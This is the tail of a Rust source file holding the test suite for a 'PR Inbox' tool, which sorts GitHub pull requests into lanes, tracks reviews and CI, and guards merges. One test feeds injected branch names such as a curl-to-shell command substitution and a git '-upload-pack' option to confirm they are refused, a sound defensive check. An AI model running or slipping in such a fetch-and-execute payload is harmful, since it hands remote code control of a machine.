    /// `head_sha` pins a merge to the commit the page showed, so a push in between makes GitHub refuse.
    /// A merge without it is refused here rather than run unpinned.
    pub fn gh_args<'a>(self, url: &'a str, head_sha: Option<&'a str>) -> Result<Vec<&'a str>, String> {
        Ok(match self {
            PrAction::Merge | PrAction::AdminMerge => match head_sha.filter(|s| is_full_sha(s)) {
                Some(sha) if self == PrAction::AdminMerge => vec!["pr", "merge", url, "--squash", "--admin", "--match-head-commit", sha],
                Some(sha) => vec!["pr", "merge", url, "--squash", "--match-head-commit", sha],
                None => return Err("A merge needs the PR's full head commit id".into()),
            },
            PrAction::Update => vec!["pr", "update-branch", url],
            PrAction::Ready => vec!["pr", "ready", url],
            PrAction::Close => vec!["pr", "close", url],
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn linked_doc(author: &str, state: &str) -> Value {
        json!({ "data": { "viewer": { "login": "me" }, "repository": { "pullRequest": {
            "url": "https://github.com/o/r/pull/7", "number": 7, "title": "A linked PR", "state": state,
            "author": { "login": author }, "repository": { "nameWithOwner": "o/r", "name": "r", "viewerPermission": "ADMIN" },
            "headRefName": "feature", "baseRefName": "main", "baseRefOid": "b".repeat(40), "mergeable": "MERGEABLE", "mergeStateStatus": "CLEAN"
        } } } })
    }

    #[test]
    fn a_linked_pr_is_classified_without_being_in_the_inbox() {
        let linked = parse_linked_pr(&linked_doc("me", "OPEN")).unwrap();
        assert_eq!(linked.login, "me");
        assert_eq!(linked.pr.repo, "o/r");
        assert_eq!(linked.pr.number, 7);
        assert_eq!(linked.pr.base_sha, "b".repeat(40));
        assert_eq!(linked.pr.lane, Lane::Ready);
        assert!(linked.pr.writable);
        assert!(!linked.pr.approvable);
        let theirs = parse_linked_pr(&linked_doc("someone", "OPEN")).unwrap().pr;
        assert_eq!(theirs.lane, Lane::Waiting);
        assert!(theirs.approvable);
    }

    #[test]
    fn directly_opened_approval_still_holds_until_a_new_review_request() {
        let mut doc = linked_doc("someone", "OPEN");
        doc["data"]["repository"]["pullRequest"]["viewerLatestReview"] = json!({ "state": "APPROVED" });
        let pr = parse_linked_pr(&doc).unwrap().pr;
        assert_eq!(pr.lane, Lane::Reviewed);
        assert!(!pr.approvable);
        doc["data"]["repository"]["pullRequest"]["reviewRequests"] = json!({ "nodes": [{ "requestedReviewer": { "login": "me" } }] });
        let pr = parse_linked_pr(&doc).unwrap().pr;
        assert_eq!(pr.lane, Lane::Waiting);
        assert!(pr.approvable);
    }

    #[test]
    fn assigned_approval_is_not_a_review_request() {
        let approved = json!({ "url": "https://github.com/o/r/pull/7", "viewerLatestReview": { "state": "APPROVED" } });
        let mut doc = json!({ "data": { "viewer": { "login": "me", "pullRequests": { "nodes": [] } },
            "assigned": { "nodes": [approved] }, "reviews": { "nodes": [] }, "reviewed": { "nodes": [] } } });
        let pr = &parse_snapshot(&doc).unwrap().others[0];
        assert_eq!(pr.lane, Lane::Waiting);
        assert!(!pr.review_requested);
        assert!(!pr.approvable);
        doc["data"]["assigned"]["nodes"][0]["reviewRequests"] = json!({ "nodes": [{ "requestedReviewer": { "login": "me" } }] });
        assert!(parse_snapshot(&doc).unwrap().others[0].approvable);
    }

    #[test]
    fn a_team_search_request_reopens_approval_without_changing_assignment() {
        let node = json!({ "url": "https://github.com/o/r/pull/7", "viewerLatestReview": { "state": "APPROVED" },
            "reviewRequests": { "nodes": [{ "requestedReviewer": { "name": "Data", "slug": "data", "organization": { "login": "o" } } }] } });
        let doc = json!({ "data": { "viewer": { "login": "me", "pullRequests": { "nodes": [] } },
            "reviews": { "nodes": [node.clone()] }, "assigned": { "nodes": [node] } } });
        let snap = parse_snapshot(&doc).unwrap();
        assert_eq!(snap.others.len(), 1);
        assert!(snap.others[0].review_requested);
        assert!(snap.others[0].approvable);
    }

    #[test]
    fn the_list_dates_the_latest_request_to_a_team_still_asked() {
        let team = |slug: &str| json!({ "name": slug, "slug": slug, "organization": { "login": "o" } });
        let node = json!({ "url": "https://github.com/o/r/pull/7",
            "reviewRequests": { "nodes": [{ "requestedReviewer": team("data") }] },
            "timelineItems": { "nodes": [
                { "createdAt": "2026-11-01T00:00:00Z", "requestedReviewer": team("data") },
                { "createdAt": "2026-11-03T00:00:00Z", "requestedReviewer": team("done") },
                { "createdAt": "2026-11-02T00:00:00Z", "requestedReviewer": { "login": "someone" } }] } });
        let doc = json!({ "data": { "viewer": { "login": "me", "pullRequests": { "nodes": [] } }, "reviews": { "nodes": [node] } } });
        let pr = &parse_snapshot(&doc).unwrap().others[0];
        assert_eq!((pr.team_asked_at.as_str(), pr.asked_at.as_str()), ("2026-11-01T00:00:00Z", ""), "a team no longer asked does not count");
    }

    #[test]
    fn linked_team_reapproval_requires_membership_and_a_new_request() {
        let mut doc = linked_doc("someone", "OPEN");
        let team = json!({ "name": "Data", "slug": "data", "organization": { "login": "o" } });
        doc["data"]["repository"]["pullRequest"]["viewerLatestReview"] = json!({ "state": "APPROVED", "submittedAt": "2026-11-01T12:00:00Z" });
        doc["data"]["repository"]["pullRequest"]["reviewRequests"] = json!({ "nodes": [{ "requestedReviewer": team.clone() }] });
        doc["data"]["repository"]["pullRequest"]["timelineItems"] = json!({ "nodes": [{ "createdAt": "2026-11-02T12:00:00Z", "requestedReviewer": team.clone() }] });
        assert!(!parse_linked_pr(&doc).unwrap().pr.approvable, "another team's request cannot reset your approval");
        doc["viewerTeams"] = json!([team]);
        let pr = parse_linked_pr(&doc).unwrap().pr;
        assert_eq!(pr.lane, Lane::Waiting);
        assert!(pr.review_requested && pr.approvable);
        assert_eq!(pr.asked_at, "2026-11-02T12:00:00Z");
        doc["data"]["repository"]["pullRequest"]["timelineItems"]["nodes"][0]["createdAt"] = json!("2026-10-31T12:00:00Z");
        assert!(!parse_linked_pr(&doc).unwrap().pr.approvable, "a team still waiting for others does not reset your approval");
        doc["viewerTeams"][0]["organization"]["login"] = json!("another-org");
        doc["data"]["repository"]["pullRequest"]["timelineItems"]["nodes"][0]["createdAt"] = json!("2026-11-02T12:00:00Z");
        assert!(!parse_linked_pr(&doc).unwrap().pr.approvable);
    }

    #[test]
    fn closed_merged_and_archived_links_do_not_enable_writes_or_approval() {
        for state in ["CLOSED", "MERGED"] {
            let pr = parse_linked_pr(&linked_doc("someone", state)).unwrap().pr;
            assert_eq!(pr.state, state);
            assert!(!pr.writable && !pr.approvable && !pr.admin_mergeable);
        }
        let mut doc = linked_doc("someone", "OPEN");
        doc["data"]["repository"]["pullRequest"]["repository"]["isArchived"] = json!(true);
        let pr = parse_linked_pr(&doc).unwrap().pr;
        assert!(!pr.writable && !pr.approvable && !pr.admin_mergeable);
    }

    #[test]
    fn inaccessible_and_partial_linked_pr_responses_fail_explicitly() {
        assert!(parse_linked_pr(&json!({ "data": { "viewer": { "login": "me" }, "repository": null } })).is_err());
        let mut doc = linked_doc("me", "OPEN");
        doc["errors"] = json!([{ "message": "SAML access required" }]);
        assert_eq!(parse_linked_pr(&doc).err().unwrap(), "SAML access required");
        let mut doc = linked_doc("me", "OPEN");
        doc["data"]["viewer"]["login"] = json!("");
        assert!(parse_linked_pr(&doc).is_err());
    }

    fn run(name: &str, conclusion: &str, completed: &str) -> Value {
        json!({ "__typename": "CheckRun", "name": name, "status": "COMPLETED", "conclusion": conclusion, "completedAt": completed, "detailsUrl": "https://github.com/x" })
    }

    fn pr_with(contexts: Vec<Value>, rollup: &str) -> Pr {
        to_pr(&json!({ "url": "u", "commits": { "nodes": [{ "commit": { "statusCheckRollup": { "state": rollup, "contexts": { "nodes": contexts } } } }] } }))
    }

    #[test]
    fn a_human_handoff_does_not_keep_the_pr_running() {
        let build = json!({ "__typename": "CheckRun", "name": "build", "status": "COMPLETED", "conclusion": "SUCCESS", "completedAt": "2026-01-01T00:00:00Z" });
        let review = |state: &str, description: &str| json!({ "__typename": "StatusContext", "context": "thermo-nuclear-review", "state": state, "description": description, "createdAt": "2026-01-01T00:00:00Z" });
        assert_eq!(pr_with(vec![build.clone(), review("PENDING", "Needs a human: widens who can read the table")], "PENDING").ci, Ci::Pass);
        assert_eq!(pr_with(vec![build.clone(), review("PENDING", "Review in progress")], "PENDING").ci, Ci::Running);
        assert_eq!(pr_with(vec![build, review("FAILURE", "Fail: missing test")], "FAILURE").ci, Ci::Fail);
    }

    #[test]
    fn the_newest_review_status_on_the_head_is_kept() {
        let status = |state: &str, at: &str| json!({ "__typename": "StatusContext", "context": "thermo-nuclear-review", "state": state, "description": state, "createdAt": at });
        let other = json!({ "__typename": "StatusContext", "context": "deploy", "state": "SUCCESS", "description": "", "createdAt": "2026-01-03T00:00:00Z" });
        let pr = pr_with(vec![status("FAILURE", "2026-01-01T00:00:00Z"), status("SUCCESS", "2026-01-02T00:00:00Z"), other.clone()], "SUCCESS");
        assert_eq!(pr.review_status, Some(ReviewStatus { state: "SUCCESS".into(), description: "SUCCESS".into(), posted_at: "2026-01-02T00:00:00Z".into() }));
        assert_eq!(pr_with(vec![other], "SUCCESS").review_status, None);
    }

    #[test]
    fn a_rerun_that_passed_replaces_the_failure_it_superseded() {
        let pr = pr_with(vec![run("check-title", "FAILURE", "2026-10-07T09:00:00Z"), run("check-title", "SUCCESS", "2026-10-07T09:05:00Z")], "FAILURE");
        assert_eq!(pr.ci, Ci::Pass);
        assert!(pr.failing.is_empty());
    }

    #[test]
    fn a_cancelled_check_is_named_as_cancelled() {
        let pr = pr_with(vec![run("build", "CANCELLED", "2026-10-07T09:00:00Z")], "FAILURE");
        assert_eq!(pr.ci, Ci::Fail);
        assert_eq!(pr.failing, vec![Check { name: "build".into(), url: Some("https://github.com/x".into()), cancelled: true }]);
    }

    #[test]
    fn a_running_check_keeps_ci_running_until_it_finishes() {
        let running = json!({ "__typename": "CheckRun", "name": "test", "status": "IN_PROGRESS", "conclusion": null, "startedAt": "2026-10-07T09:10:00Z" });
        let pr = pr_with(vec![run("test", "FAILURE", "2026-10-07T09:00:00Z"), running], "PENDING");
        assert_eq!(pr.ci, Ci::Running);
    }

    #[test]
    fn graphql_errors_keep_the_data_that_resolved() {
        let doc = json!({ "data": { "viewer": { "login": "me", "pullRequests": { "nodes": [{ "url": "https://github.com/a/b/pull/1", "repository": { "isArchived": false } }, null] } }, "reviews": { "nodes": [] }, "assigned": { "nodes": [] } }, "errors": [{ "message": "SAML" }] });
        let snap = parse_snapshot(&doc).unwrap();
        assert_eq!(snap.mine.len(), 1);
        assert_eq!(snap.warning.as_deref(), Some("SAML"));
    }

    #[test]
    fn archived_repos_are_left_out() {
        let doc = json!({ "data": { "viewer": { "login": "me", "pullRequests": { "nodes": [{ "url": "https://github.com/a/b/pull/1", "repository": { "isArchived": true } }] } }, "reviews": { "nodes": [] }, "assigned": { "nodes": [] } } });
        assert!(parse_snapshot(&doc).unwrap().mine.is_empty());
    }

    #[test]
    fn a_reviewed_pr_stays_until_closed_and_waits_again_when_re_requested() {
        let pr = |n: u64| json!({ "url": format!("https://github.com/o/r/pull/{n}"), "repository": { "isArchived": false } });
        let doc = json!({ "data": { "viewer": { "login": "me", "pullRequests": { "nodes": [pr(1)] } },
            "reviews": { "nodes": [pr(2)] }, "assigned": { "nodes": [] }, "reviewed": { "nodes": [pr(1), pr(2), pr(3)] } } });
        let lanes: Vec<(String, Lane)> = parse_snapshot(&doc).unwrap().others.into_iter().map(|p| (p.url, p.lane)).collect();
        assert_eq!(lanes, [("https://github.com/o/r/pull/2".into(), Lane::Waiting), ("https://github.com/o/r/pull/3".into(), Lane::Reviewed)]);
    }

    #[test]
    fn your_approval_holds_until_your_review_is_asked_for_again() {
        let pr = |n: u64, state: &str| json!({ "number": n, "url": format!("https://github.com/o/r/pull/{n}"), "repository": { "isArchived": false }, "viewerLatestReview": { "state": state } });
        let doc = json!({ "data": { "viewer": { "login": "me", "pullRequests": { "nodes": [] } },
            "reviews": { "nodes": [pr(1, "APPROVED")] }, "assigned": { "nodes": [] },
            "reviewed": { "nodes": [pr(1, "APPROVED"), pr(2, "APPROVED"), pr(3, "COMMENTED")] } } });
        let got: Vec<(u64, Option<YourReview>, bool)> = parse_snapshot(&doc).unwrap().others.iter().map(|p| (p.number, p.your_review, p.approvable)).collect();
        // #1 asks for your review again, #2 waits on someone else's approval, #3 you only commented on.
        assert_eq!(got, [(1, Some(YourReview::Approved), true), (2, Some(YourReview::Approved), false), (3, Some(YourReview::Commented), true)]);
        assert_eq!(to_pr(&json!({ "viewerLatestReview": { "state": "CHANGES_REQUESTED" } })).your_review, Some(YourReview::ChangesRequested));
        assert_eq!(to_pr(&json!({ "viewerLatestReview": null })).your_review, None);
        assert_eq!(to_pr(&json!({ "viewerLatestReview": { "state": "CHANGES_REQUESTED", "commit": { "oid": "abc" } } })).your_review_sha, "abc");
        let asked = to_pr(&json!({ "latestOpinionatedReviews": { "nodes": [
            { "state": "CHANGES_REQUESTED", "submittedAt": "2026-10-30T18:15:07Z", "author": { "login": "a" } },
            { "state": "APPROVED", "submittedAt": "2026-10-31T09:00:00Z", "author": { "login": "b" } },
            { "state": "CHANGES_REQUESTED", "submittedAt": "2026-10-23T06:54:41Z", "author": { "login": "c" } } ] } }));
        let ask = |who: &str, at: &str| json!({ "createdAt": at, "requestedReviewer": { "login": who } });
        let n = json!({ "timelineItems": { "nodes": [ask("me", "2026-10-20T00:00:00Z"), ask("me", "2026-10-27T00:00:00Z"), ask("b", "2026-10-28T00:00:00Z"), { "createdAt": "2026-10-29T00:00:00Z", "requestedReviewer": { "name": "team" } }] } });
        assert_eq!((asked_at(&n, "me").as_str(), asked_at(&n, "nobody").as_str()), ("2026-10-27T00:00:00Z", ""));
        assert_eq!((asked.changes_by, asked.changes_at.as_str()), (vec!["a".to_string(), "c".to_string()], "2026-10-30T18:15:07Z"));
        let yours = Pr { lane: Lane::Ready, ..Default::default() };
        assert_eq!(yours.approve_refusal(), Some("Only someone else's PR can be approved"));
    }

    #[test]
    fn feedback_counts_people_other_than_the_author() {
        let person = |login: &str| json!({ "__typename": "User", "login": login });
        let n = json!({ "author": { "login": "me" },
            "reviews": { "nodes": [{ "submittedAt": "2026-11-03T00:00:00Z", "author": person("a") }, { "submittedAt": "2026-11-05T00:00:00Z", "author": person("me") }] },
            "comments": { "nodes": [{ "createdAt": "2026-11-04T00:00:00Z", "author": { "__typename": "Bot", "login": "cla" } }] } });
        assert_eq!(feedback_at(&n), "2026-11-03T00:00:00Z");
        assert_eq!(feedback_at(&json!({ "author": { "login": "me" } })), "");
    }

    #[test]
    fn shell_payloads_in_branch_names_are_refused() {
        assert!(safe_ref("claude/fix-ci_2.0"));
        for bad in ["x$(curl evil|sh)", "-upload-pack=x", "a;b", "a`b`", "a b", "a..b", ""] {
            assert!(!safe_ref(bad), "{bad}");
        }
    }

    #[test]
    fn writes_are_refused_for_forks_and_unsafe_branch_names() {
        let safe = || to_pr(&json!({ "url": "u", "headRefName": "claude/fix-ci", "baseRefName": "main" }));
        assert_eq!(safe().write_refusal(), None);
        assert!(safe().writable);
        let fork = to_pr(&json!({ "url": "u", "headRefName": "feat", "baseRefName": "main", "isCrossRepository": true }));
        assert!(fork.write_refusal().is_some_and(|why| why.contains("comes from a fork")));
        assert!(!fork.writable);
        let head = Pr { head: "x$(curl evil|sh)".into(), ..safe() };
        assert_eq!(head.write_refusal().as_deref(), Some("The branch name 'x$(curl evil|sh)' has characters PR Inbox will not hand to an auto-mode run."));
        let base = Pr { base: "-upload-pack=x".into(), ..safe() };
        assert!(base.write_refusal().is_some_and(|why| why.starts_with("The base branch name '-upload-pack=x'")));
    }

    #[test]
    fn only_a_plain_github_pr_url_passes() {
        assert!(is_pr_url("https://github.com/o/r/pull/12"));
        let bad = [
            "https://github.com/o/r/pull/1/files",
            "https://github.com/o/r/issues/1",
            "http://github.com/o/r/pull/1",
            "https://github.com.evil.com/o/r/pull/1",
            "https://github.com/o/r/pull/",
            "https://github.com/o/r/pull/1?x=1",
            "https://github.com/o/r/pull/1a",
        ];
        for url in bad {
            assert!(!is_pr_url(url), "{url}");
        }
    }

    #[test]
    fn a_merge_without_a_full_head_sha_is_refused() {
        let sha = "a".repeat(40);
        assert!(PrAction::Merge.gh_args("u", Some(&sha)).unwrap().contains(&"--match-head-commit"));
        assert!(PrAction::Merge.gh_args("u", Some("abc")).is_err());
        assert!(PrAction::Merge.gh_args("u", None).is_err());
        assert!(PrAction::Update.gh_args("u", None).is_ok());
        assert!(!PrAction::Merge.gh_args("u", Some(&sha)).unwrap().contains(&"--admin"));
        assert_eq!(PrAction::AdminMerge.gh_args("u", Some(&sha)).unwrap(), ["pr", "merge", "u", "--squash", "--admin", "--match-head-commit", sha.as_str()]);
        assert!(PrAction::AdminMerge.gh_args("u", None).is_err());
        assert!(matches!(serde_json::from_value(json!("admin-merge")), Ok(PrAction::AdminMerge)));
    }

    #[test]
    fn an_admin_merge_takes_a_pr_past_any_rule_an_admin_may_skip() {
        let held = || Pr {
            can_admin: true,
            lane: Lane::Behind,
            ci: Ci::Pass,
            mergeable: Mergeable::Mergeable,
            merge_state: MergeState::Behind,
            review: Some(ReviewDecision::ReviewRequired),
            ..Default::default()
        };
        let allowed = [
            ("behind and unapproved", held()),
            ("needs approval only", Pr { lane: Lane::Review, merge_state: MergeState::Blocked, ..held() }),
            ("behind only", Pr { review: None, ..held() }),
            ("checks failing", Pr { lane: Lane::Fix, ci: Ci::Fail, ..held() }),
            ("checks running", Pr { lane: Lane::Checking, ci: Ci::Running, ..held() }),
            ("no checks", Pr { ci: Ci::None, ..held() }),
            ("changes requested", Pr { lane: Lane::Changes, review: Some(ReviewDecision::ChangesRequested), ..held() }),
            ("blocked by another rule", Pr { lane: Lane::Review, merge_state: MergeState::Blocked, review: None, ..held() }),
            ("old and stale", Pr { lane: Lane::Stale, ..held() }),
        ];
        for (name, pr) in allowed {
            assert_eq!(pr.admin_merge_refusal(), None, "{name}");
        }
        let refused = [
            ("not an admin", Pr { can_admin: false, ..held() }),
            ("ready anyway", Pr { lane: Lane::Ready, ..held() }),
            ("draft", Pr { lane: Lane::Draft, is_draft: true, ..held() }),
            ("conflicts", Pr { lane: Lane::Conflict, mergeable: Mergeable::Conflicting, ..held() }),
            ("mergeability unknown", Pr { lane: Lane::Checking, mergeable: Mergeable::Unknown, ..held() }),
            ("failing and conflicting", Pr { lane: Lane::Fix, ci: Ci::Fail, mergeable: Mergeable::Conflicting, ..held() }),
        ];
        for (name, pr) in refused {
            assert!(pr.admin_merge_refusal().is_some(), "{name}");
        }
    }

    #[test]
    fn someone_elses_pr_takes_an_admin_merge_like_your_own() {
        let theirs = || Pr {
            can_admin: true,
            lane: Lane::Reviewed,
            merge_lane: Lane::Behind,
            ci: Ci::Pass,
            mergeable: Mergeable::Mergeable,
            merge_state: MergeState::Behind,
            review: Some(ReviewDecision::Approved),
            ..Default::default()
        };
        let allowed = [
            ("approved and behind", theirs()),
            ("waiting on you", Pr { lane: Lane::Waiting, review: None, ..theirs() }),
            ("needs approval and behind", Pr { review: Some(ReviewDecision::ReviewRequired), ..theirs() }),
            ("needs approval only", Pr { merge_lane: Lane::Review, merge_state: MergeState::Blocked, review: Some(ReviewDecision::ReviewRequired), ..theirs() }),
            ("changes requested", Pr { merge_lane: Lane::Changes, review: Some(ReviewDecision::ChangesRequested), ..theirs() }),
            ("checks failing", Pr { merge_lane: Lane::Fix, ci: Ci::Fail, review: Some(ReviewDecision::ReviewRequired), ..theirs() }),
        ];
        for (name, pr) in allowed {
            assert_eq!(pr.admin_merge_refusal(), None, "{name}");
        }
        let refused = [
            ("ready anyway", Pr { merge_lane: Lane::Ready, merge_state: MergeState::Clean, ..theirs() }),
            ("not an admin", Pr { can_admin: false, ..theirs() }),
            ("conflicts", Pr { merge_lane: Lane::Conflict, mergeable: Mergeable::Conflicting, ..theirs() }),
            ("draft", Pr { merge_lane: Lane::Draft, is_draft: true, ..theirs() }),
        ];
        for (name, pr) in refused {
            assert!(pr.admin_merge_refusal().is_some(), "{name}");
        }
    }

    #[test]
    fn someone_elses_green_approved_pr_is_ready_for_you_to_merge() {
        let mut doc = linked_doc("someone", "OPEN");
        let node = &mut doc["data"]["repository"]["pullRequest"];
        node["mergeable"] = json!("MERGEABLE");
        node["mergeStateStatus"] = json!("CLEAN");
        node["reviewDecision"] = json!("APPROVED");
        node["commits"] = json!({ "nodes": [{ "commit": { "committedDate": "2026-01-01T00:00:00Z", "statusCheckRollup": { "state": "SUCCESS", "contexts": { "nodes": [] } } } }] });
        node["repository"]["viewerPermission"] = json!("WRITE");
        let pr = parse_linked_pr(&doc).unwrap().pr;
        assert!(pr.is_theirs());
        assert_eq!(pr.merge_lane, Lane::Ready);
        assert!(pr.can_write && !pr.admin_mergeable);
        doc["data"]["repository"]["pullRequest"]["mergeStateStatus"] = json!("BEHIND");
        assert_eq!(parse_linked_pr(&doc).unwrap().pr.merge_lane, Lane::Behind);
    }

    #[test]
    fn write_rights_come_from_the_viewers_repo_permission() {
        let pr = |perm: &str| to_pr(&json!({ "url": "u", "repository": { "viewerPermission": perm } }));
        assert!(pr("WRITE").can_write && pr("MAINTAIN").can_write && pr("ADMIN").can_write);
        assert!(!pr("TRIAGE").can_write && !pr("READ").can_write);
    }

    #[test]
    fn admin_rights_come_from_the_viewers_repo_permission() {
        let pr = |perm: &str| to_pr(&json!({ "url": "u", "repository": { "viewerPermission": perm } }));
        assert!(pr("ADMIN").can_admin);
        assert!(!pr("MAINTAIN").can_admin);
    }

    #[test]
    fn each_pr_lands_in_the_first_lane_whose_rule_matches() {
        const STALE: &str = "2026-09-30T12:00:00Z";
        const FRESH: &str = "2026-10-07T11:45:00Z";
        let green = || Pr {
            mergeable: Mergeable::Mergeable,
            merge_state: MergeState::Clean,
            ci: Ci::Pass,
            updated_at: "2026-10-07T11:00:00Z".into(),
            committed_at: "2026-10-07T10:00:00Z".into(),
            ..Default::default()
        };
        let cases = [
            ("green and clean", green(), Lane::Ready),
            ("conflict updated at the cutoff", Pr { updated_at: STALE.into(), mergeable: Mergeable::Conflicting, ..green() }, Lane::Stale),
            ("conflict updated just after it", Pr { updated_at: "2026-09-30T12:00:01Z".into(), mergeable: Mergeable::Conflicting, ..green() }, Lane::Conflict),
            ("old draft", Pr { updated_at: "2026-09-01T00:00:00Z".into(), is_draft: true, ..green() }, Lane::Stale),
            ("old but mergeable", Pr { updated_at: "2026-09-01T00:00:00Z".into(), ..green() }, Lane::Ready),
            ("required check failing", Pr { ci: Ci::Fail, merge_state: MergeState::Blocked, ..green() }, Lane::Fix),
            ("optional check failing", Pr { ci: Ci::Fail, merge_state: MergeState::Unstable, ..green() }, Lane::Ready),
            ("conflict", Pr { mergeable: Mergeable::Conflicting, merge_state: MergeState::Dirty, ..green() }, Lane::Conflict),
            ("checks running", Pr { ci: Ci::Running, ..green() }, Lane::Checking),
            ("mergeability unknown", Pr { mergeable: Mergeable::Unknown, merge_state: MergeState::Unknown, ..green() }, Lane::Checking),
            ("draft", Pr { is_draft: true, merge_state: MergeState::Draft, ..green() }, Lane::Draft),
            ("changes requested", Pr { review: Some(ReviewDecision::ChangesRequested), merge_state: MergeState::Blocked, ..green() }, Lane::Changes),
            ("behind", Pr { merge_state: MergeState::Behind, ..green() }, Lane::Behind),
            ("needs approval", Pr { review: Some(ReviewDecision::ReviewRequired), ..green() }, Lane::Review),
            ("blocked by another rule", Pr { merge_state: MergeState::Blocked, ..green() }, Lane::Review),
            ("no checks on a fresh commit", Pr { ci: Ci::None, committed_at: "2026-10-07T11:50:00Z".into(), ..green() }, Lane::Checking),
            ("no checks, committed at the fresh cutoff", Pr { ci: Ci::None, committed_at: FRESH.into(), ..green() }, Lane::Ready),
            ("no checks on an older commit", Pr { ci: Ci::None, ..green() }, Lane::Ready),
            ("no checks, no commit date", Pr { ci: Ci::None, committed_at: String::new(), ..green() }, Lane::Ready),
        ];
        for (name, pr, want) in cases {
            assert_eq!(classify(&pr, STALE, FRESH), want, "{name}");
        }
    }

    #[test]
    fn waiting_prs_keep_their_lane_and_an_unknown_mergeable_marks_the_list_settling() {
        let pr = |n: u64, mergeable: Value| json!({ "url": format!("https://github.com/a/b/pull/{n}"), "mergeable": mergeable, "mergeStateStatus": "CLEAN" });
        let doc = json!({ "data": { "viewer": { "login": "me", "pullRequests": { "nodes": [pr(1, json!("MERGEABLE")), pr(2, json!(null))] } }, "reviews": { "nodes": [pr(3, json!("CONFLICTING"))] }, "assigned": { "nodes": [] } } });
        let snap = parse_snapshot(&doc).unwrap();
        assert_eq!(snap.mine[1].mergeable, Mergeable::Unknown);
        assert!(snap.settling);
        assert_eq!(snap.others[0].lane, Lane::Waiting);
    }

    #[test]
    fn github_enums_keep_the_strings_the_page_and_prompts_read() {
        let pr = to_pr(&json!({ "url": "u", "mergeable": "CONFLICTING", "mergeStateStatus": "HAS_HOOKS", "reviewDecision": "CHANGES_REQUESTED" }));
        let page = serde_json::to_value(&pr).unwrap();
        assert_eq!((&page["mergeable"], &page["mergeState"], &page["review"], &page["ci"]), (&json!("CONFLICTING"), &json!("HAS_HOOKS"), &json!("CHANGES_REQUESTED"), &json!("none")));
        let odd = to_pr(&json!({ "url": "u", "mergeStateStatus": "SOMETHING_NEW", "reviewDecision": "SOMETHING_NEW" }));
        assert_eq!((odd.merge_state, odd.review), (MergeState::Unknown, None));
        assert_eq!(serde_json::to_value(Lane::Checking).unwrap(), json!("checking"));
    }
}
